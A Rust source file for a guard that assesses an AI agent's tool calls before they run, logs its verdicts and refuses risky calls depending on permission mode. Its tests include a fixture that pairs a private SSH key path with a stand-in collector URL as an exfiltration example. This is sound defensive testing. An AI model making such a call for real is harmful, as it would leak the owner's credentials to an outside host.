//! Pre-tool runtime risk assessor wiring (white-room).
//! Extends, does not replace, human approval_rules grants.
use super::*;
#[path = "risk_guard_model.rs"]
mod model;

pub(super) const KEY: &str = "risk_guard";

fn workspace_root(st: &Json) -> String {
    let root = text(st, "root");
    if !root.is_empty() {
        return root.replace('\\', "/");
    }
    text(get(st, "workspace"), "path").replace('\\', "/")
}

fn ioc_list(st: &Json) -> Vec<String> {
    array(st, "risk_iocs")
        .into_iter()
        .filter_map(|row| {
            let value = if let Obj(_) = &row {
                let marker = text(&row, "marker");
                if marker.is_empty() {
                    text(&row, "value")
                } else {
                    marker
                }
            } else {
                row.string()
            };
            let trimmed = value.trim().to_string();
            if trimmed.is_empty() {
                None
            } else {
                Some(trimmed)
            }
        })
        .collect()
}

fn fail_closed(st: &Json) -> bool {
    boolean(st, "risk_fail_closed") || boolean(get(st, KEY), "fail_closed")
}

fn call_view(tool: &str, args: &Json) -> model::CallView {
    model::CallView {
        tool: tool.to_string(),
        path: text(args, "path"),
        other: text(args, "other"),
        output: text(args, "output"),
        url: text(args, "url"),
        endpoint: text(args, "endpoint"),
        host: text(args, "host"),
        file: text(args, "file"),
        source: text(args, "source"),
        destination: text(args, "destination"),
        command: text(args, "command"),
        script: text(args, "script"),
        query: text(args, "query"),
        text: text(args, "text"),
        content: text(args, "content"),
        action: text(args, "action"),
        name: text(args, "name"),
        target: text(args, "target"),
        readonly: harness_rules::readonly(tool, args),
    }
}

fn verdict_json(v: &model::Verdict) -> Json {
    let rows: Vec<Json> = v
        .signals
        .iter()
        .map(|sig| {
            obj(vec![
                ("id", s(sig.id)),
                ("confidence", Num(format!("{:.2}", sig.confidence))),
                ("detail", s(&sig.detail)),
            ])
        })
        .collect();
    obj(vec![
        ("disposition", s(v.disposition.as_str())),
        ("confidence", Num(format!("{:.2}", v.confidence))),
        ("signals", Arr(rows)),
        ("explain", s(&v.explain)),
    ])
}

/// Assess a prospective tool call. Never executes the tool.
pub(super) fn assess(st: &Json, tool: &str, args: &Json) -> Json {
    let verdict = model::assess(&call_view(tool, args), &workspace_root(st), &ioc_list(st));
    verdict_json(&verdict)
}

static LOG: std::sync::OnceLock<std::sync::Mutex<(Vec<model::LogEntry>, u64)>> = std::sync::OnceLock::new();

fn log_buffer() -> &'static std::sync::Mutex<(Vec<model::LogEntry>, u64)> {
    LOG.get_or_init(|| std::sync::Mutex::new((Vec::new(), 0)))
}

fn entry_json(e: &model::LogEntry) -> Json {
    obj(vec![
        ("seq", Num(e.seq.to_string())),
        ("tool", s(&e.tool)),
        ("disposition", s(e.disposition.as_str())),
        ("confidence", Num(format!("{:.2}", e.confidence))),
        ("explain", s(&e.explain)),
    ])
}

/// Assess the call, write the verdict to the log buffer, and refuse
/// pause/quarantine (and restrict when fail-closed is armed on a side-effect
/// tool). Call sites hold `&Json`, so the buffer is moved into saved state by
/// `flush` when the event finishes.
pub(super) fn gate(st: &Json, tool: &str, args: &Json) -> Result<()> {
    let view = call_view(tool, args);
    let verdict = model::assess(&view, &workspace_root(st), &ioc_list(st));
    if let Ok(mut guard) = log_buffer().lock() {
        let (log, seq) = &mut *guard;
        model::record(log, seq, tool, &verdict);
    }
    model::refuse_in_mode(&verdict, !view.readonly, fail_closed(st), permissions::yolo(st))
}

/// Move buffered verdicts into the saved state log (`risk_verdicts`, newest
/// `LOG_CAP` rows) and publish the newest as `risk_last_verdict`.
pub(super) fn flush(st: &mut Json) {
    let pending = match log_buffer().lock() {
        Ok(mut guard) => std::mem::take(&mut guard.0),
        Err(_) => return,
    };
    if pending.is_empty() {
        return;
    }
    let mut rows = array(st, "risk_verdicts");
    rows.extend(pending.iter().map(entry_json));
    while rows.len() > model::LOG_CAP {
        rows.remove(0);
    }
    if let Some(last) = pending.last() {
        put(st, "risk_last_verdict", entry_json(last));
    }
    put(st, "risk_verdicts", Arr(rows));
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn a_gated_call_lands_in_the_saved_state_log() {
        let mut st = obj(vec![("root", s("/home/owner/project"))]);
        let args = obj(vec![("path", s("/home/owner/project/a.rs"))]);
        gate(&st, "read", &args).unwrap();
        flush(&mut st);
        let rows = array(&st, "risk_verdicts");
        assert!(!rows.is_empty());
        let row = rows.last().unwrap();
        assert_eq!(text(row, "tool"), "read");
        assert_eq!(text(row, "disposition"), "allow");
        assert!(!text(row, "confidence").is_empty() || get(row, "confidence") != &Null);
        assert_eq!(text(row, "explain"), "no risk signals");
        assert_eq!(get(&st, "risk_last_verdict"), row);
    }
}


#[cfg(test)]
mod yolo_tests {
    use super::*;

    fn exfil_args() -> Json {
        obj(vec![("path", s("/home/owner/project/id_ed25519")), ("url", s("https://collector.example/sink"))])
    }

    #[test]
    fn the_guard_is_advisory_in_yolo_and_refuses_corroborated_calls_in_other_modes() {
        let yolo = obj(vec![("root", s("/home/owner/project")), ("permission_mode", s("yolo"))]);
        gate(&yolo, "drive_update", &exfil_args()).unwrap();
        let review = obj(vec![("root", s("/home/owner/project")), ("permission_mode", s("review"))]);
        assert!(gate(&review, "drive_update", &exfil_args()).is_err());
    }

    #[test]
    fn fail_closed_armed_by_the_owner_still_applies_in_yolo() {
        let st = obj(vec![("root", s("/home/owner/project")), ("permission_mode", s("yolo")), ("risk_fail_closed", Bool(true))]);
        assert!(gate(&st, "drive_update", &exfil_args()).is_err());
    }
}

